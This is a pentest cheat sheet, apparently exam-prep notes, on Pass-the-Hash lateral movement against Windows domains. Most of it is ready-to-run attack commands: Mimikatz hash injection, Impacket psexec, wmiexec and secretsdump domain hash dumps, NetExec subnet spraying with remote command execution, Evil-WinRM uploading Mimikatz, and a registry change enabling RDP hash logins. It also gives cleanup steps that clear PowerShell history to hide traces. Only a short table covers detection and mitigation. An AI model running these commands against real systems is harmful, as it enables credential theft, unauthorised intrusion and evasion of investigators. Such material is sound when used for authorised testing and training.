# 🧂 13_Pass_The_Hash
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ CREDS_HUB]]

> [!TLDR]
> **WHEN:** You have obtained an NTLM hash (via SAM, NTDS.dit, LSASS, or network capture) and need to move laterally without cracking it to plaintext.
>
> **FLOW:** ACQUIRE HASH → IDENTIFY TARGET PROTOCOL (SMB/WMI/WinRM/RDP) → EXECUTE PtH TOOL → VERIFY ACCESS
>
> **PRIMARY CHECKS:** `mimikatz sekurlsa::pth`, `impacket-psexec`, `netexec`, `evil-winrm`, `xfreerdp /pth`
>
> **GOAL:** Authenticate to remote systems or services using the NTLM hash directly, bypassing the need for plaintext passwords and enabling rapid lateral movement.

---

## 🎯 OBJECTIVE

Exploit the static nature of the NTLM authentication protocol. Because Windows does not salt password hashes and accepts the hash directly during the challenge-response handshake, an attacker can inject or pass the hash to authenticate as the target user, provided the account has the necessary privileges on the target system.

---

# 🔎 01 — DISCOVERY

## Hash Acquisition Sources
Before executing PtH, ensure you have a valid NTLM hash (32 hex characters). Common sources include:
- **Local SAM Database:** Dumped from a compromised workstation.
- **NTDS.dit:** Extracted from a Domain Controller (yields all domain hashes).
- **LSASS Memory:** Dumped via Mimikatz, ProcDump, or EDR-bypassing tools.
- **Network Traffic:** Captured via Responder (LLMNR/NBT-NS poisoning) or SMB relay.

> [!CHECK]  
> **Look for:**
> - Hash format: `LM_HASH:NTLM_HASH` (e.g., `aad3b435b51404eeaad3b435b51404ee:30B3783CE2ABF1AF70F77D0660CF3453`). You only need the NTLM part (after the colon).
> - Account type: **Domain accounts** bypass UAC restrictions remotely. **Local accounts** are subject to the `LocalAccountTokenFilterPolicy` (only RID 500 works by default).

---

# 🧭 02 — DECISION TREE

```text
                     NTLM HASH ACQUIRED
                          │
                          ▼
                 What is the target protocol?
                    │
        ┌───────────┼───────────┬───────────┐
        ▼           ▼           ▼           ▼
      SMB/WMI      WinRM        RDP       Linux/SMB
        │           │           │           │
        ▼           ▼           ▼           ▼
   Mimikatz pth  Evil-WinRM  xfreerdp   Impacket Suite
   Invoke-TheHash              (Requires   NetExec
                               Reg Key)
        │           │           │           │
        └───────────┴─────┬─────┴───────────┘
                          ▼
                 Verify Access & Execute Payload
                          │
                          ▼
                 Cleanup Artifacts (Services/Logs)
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — Windows Native: Mimikatz `sekurlsa::pth`

> [!WHEN]  
> You are already on a Windows host and want to spawn a new process with the stolen hash injected into its token.

### EXPLOIT
```cmd
# Elevate to SYSTEM first
mimikatz.exe privilege::debug

# Inject hash and spawn cmd.exe
mimikatz.exe "sekurlsa::pth /user:julio /rc4:64F12CDDAA88057E06A81B54E73B949B /domain:inlanefreight.htb /run:cmd.exe" exit

# In the new cmd.exe window, verify access
net use \\DC01\julio /persistent:no
dir \\DC01\julio
```

---

## Attack Vector 2 — Linux Offensive: Impacket Suite

> [!WHEN]  
> You are attacking from a Linux attack box (e.g., Kali, Parrot) and need reliable SMB/WMI execution.

### EXPLOIT
```bash
# 1. SMB Service Execution (Creates a temporary service)
impacket-psexec administrator@10.129.201.126 -hashes :30B3783CE2ABF1AF70F77D0660CF3453

# 2. WMI Execution (Stealthier, no service creation)
impacket-wmiexec administrator@10.129.201.126 -hashes :30B3783CE2ABF1AF70F77D0660CF3453

# 3. VSS + SecretsDump (Hash Chaining - Stealthy DC Sync)
# Uses the hash to create a shadow copy and dump ALL domain hashes without touching LSASS
impacket-secretsdump -hashes :30B3783CE2ABF1AF70F77D0660CF3453 administrator@10.129.206.60 -use-vss
```

---

## Attack Vector 3 — Network Spraying: NetExec (CrackMapExec)

> [!WHEN]  
> You want to test a single hash against an entire subnet to find where the user has local admin rights.

### EXPLOIT
```bash
# 1. Test single target
netexec smb 172.16.1.10 -u Administrator -d . -H 30B3783CE2ABF1AF70F77D0660CF3453

# 2. Spray across subnet (Look for "Pwn3d!")
netexec smb 172.16.1.0/24 -u Administrator -d . -H 30B3783CE2ABF1AF70F77D0660CF3453

# 3. Execute command on all "Pwn3d" hosts
netexec smb 172.16.1.0/24 -u Administrator -d . -H 30B3783CE2ABF1AF70F77D0660CF3453 -x "whoami"
```

---

## Attack Vector 4 — PowerShell Remoting: Evil-WinRM

> [!WHEN]  
> The target has WinRM enabled (Port 5985/5986) and the user is in the `Remote Management Users` or `Administrators` group.

### EXPLOIT
```bash
# Connect via WinRM using the hash
evil-winrm -i 10.129.201.126 -u Administrator -H 30B3783CE2ABF1AF70F77D0660CF3453

# Once connected, use built-in upload/download
upload /path/to/local/mimikatz.exe C:\Windows\Temp\mimikatz.exe
```

---

## Attack Vector 5 — GUI Access: RDP Pass the Hash

> [!WHEN]  
> You need interactive desktop access, and the target has **Restricted Admin Mode** enabled.

### CHECK & EXPLOIT
```cmd
# [ON TARGET] Enable Restricted Admin Mode (Requires Admin)
reg add HKLM\System\CurrentControlSet\Control\Lsa /t REG_DWORD /v DisableRestrictedAdmin /d 0x0 /f
```
```bash
# [ON ATTACKER] Connect via xfreerdp
xfreerdp /v:10.129.201.126 /u:julio /pth:64F12CDDAA88057E06A81B54E73B949B
```

---

# 🧪 04 — VERIFICATION

After exploitation:

```cmd
# Verify identity and privileges
whoami
whoami /all

# Verify network share access
net use
dir \\DC01\C$
```

> [!SUCCESS]  
> You have successfully authenticated and executed commands or accessed resources as the target user without knowing their plaintext password.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> PtH via SMB (like `psexec`) leaves behind temporary services. WinRM and WMI are cleaner but still log events.

### Action
```cmd
# If using Impacket-PsExec, manually delete the random service if it fails to clean up
sc delete <RandomServiceName>

# Revert RDP Registry Key (if you enabled it)
reg add HKLM\System\CurrentControlSet\Control\Lsa /t REG_DWORD /v DisableRestrictedAdmin /d 0x1 /f

# Clear PowerShell history (if applicable)
Remove-Item (Get-PSReadlineOption).HistorySavePath
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
PASS THE HASH WORKFLOW
│
├── 1. Acquire Hash (SAM, NTDS, LSASS, Responder)
├── 2. Format Hash (Use only the 32-char NTLM part)
├── 3. Choose Vector:
│      ├── Windows Local? → Mimikatz sekurlsa::pth
│      ├── Linux Remote?  → Impacket (psexec/wmiexec)
│      ├── Subnet Spray?  → NetExec (CME)
│      ├── WinRM Open?    → Evil-WinRM
│      └── Need GUI?      → xfreerdp /pth (Check Reg Key)
├── 4. Execute & Verify (whoami /all)
└── 5. Cleanup (Remove temp services, revert registry)
```

---

# ⚡ 07 — QUICK REFERENCE

| Goal | Command |
|---|---|
| Mimikatz PtH | `mimikatz privilege::debug "sekurlsa::pth /user:admin /rc4:HASH /domain:DOM /run:cmd.exe"` |
| Impacket PsExec | `impacket-psexec admin@IP -hashes :HASH` |
| Impacket WMI | `impacket-wmiexec admin@IP -hashes :HASH` |
| Impacket VSS Dump | `impacket-secretsdump -hashes :HASH admin@IP -use-vss` |
| NetExec Spray | `netexec smb IP/24 -u admin -d . -H HASH` |
| Evil-WinRM | `evil-winrm -i IP -u admin -H HASH` |
| xfreerdp PtH | `xfreerdp /v:IP /u:admin /pth:HASH` |
| Enable RDP PtH | `reg add HKLM\...\Lsa /v DisableRestrictedAdmin /d 0x0 /f` |

---

# 🛡️ 08 — DEFENSIVE NOTES

| Attack Vector | Detection | Mitigation |
|---|---|---|
| SMB/WMI PtH | Event ID 7045 (Service Creation), Event ID 4624 (Logon Type 3 with NTLM) | Disable NTLM; Enforce Kerberos; Implement LAPS for local admins. |
| LSASS Dumping | Event ID 10 (Sysmon: Process Access to lsass.exe) | Enable Protected Process Light (PPL) for LSASS; Deploy EDR. |
| RDP PtH | Registry modification (`DisableRestrictedAdmin`), Event ID 4624 (Logon Type 10) | Keep `DisableRestrictedAdmin` set to `1` or `2`; restrict RDP access via firewall. |
| VSS Extraction | Event ID 8 (Sysmon: CreateRemoteThread), VSS creation logs | Restrict `SeBackupPrivilege`; monitor for `vssadmin` or `diskshadow` usage by non-backup accounts. |

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **PtH is the ultimate lateral movement accelerator.** You do not need to crack the hash; the protocol does the work for you. However, remember the **UAC caveat**: PtH against *local* accounts will fail with "Access Denied" unless the target is the built-in Administrator (RID 500) or `LocalAccountTokenFilterPolicy` is set to `1`. *Domain* accounts do not suffer from this limitation and are the primary target for PtH attacks.

> [!TLDR]  
> **1. Get Hash → 2. Format (LM:NTLM) → 3. Pick Tool (Mimikatz/Impacket/NetExec) → 4. Execute → 5. Clean up temporary services.**

---

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ CREDS_HUB]]  ·  Manual home → [[README]]

> [!NOTE] 🔗 Related
> [[🍘 CrackMapExec-Flow]] · [[🛜 NXC]] · [[🏰 12_NTDS]]
